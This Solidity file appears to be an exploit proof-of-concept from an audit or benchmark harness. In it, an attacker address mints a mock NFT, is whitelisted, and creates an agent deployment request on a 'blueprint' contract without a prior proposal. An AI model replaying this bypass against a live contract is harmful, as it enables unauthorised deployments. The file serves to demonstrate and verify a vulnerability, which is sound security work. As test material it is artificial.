// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;

import "./ExhibitHarness.sol";
import "../MockERC721.sol";

contract Exploit_128_L09_r2 is ExhibitHarness {
    function exploit() internal override {
        _impact("token_decimals", 18);

        address attacker = address(0xA11CE);
        _attacker(attacker);

        MockERC721 nft = new MockERC721();
        uint256 tokenId = 4242;

        blueprint.setNFTContractAddress(address(nft));
        nft.mint(attacker, tokenId);
        blueprint.addWhitelistAddress(attacker);

        bytes32 freshProjectId = keccak256("project-without-proposal");
        address privateWorker = address(0xBEEF);

        vm.prank(attacker);
        bytes32 requestID = blueprint.createAgentWithWhitelistUsers(
            freshProjectId,
            "dummy-base64-proposal",
            privateWorker,
            "https://server.example",
            tokenId
        );

        assertTrue(requestID != bytes32(0), "deployment request was not created without a proposal");
        assertTrue(
            blueprint.getLatestDeploymentRequestID(attacker) != bytes32(0),
            "deployment request was not created without a proposal"
        );
    }
}

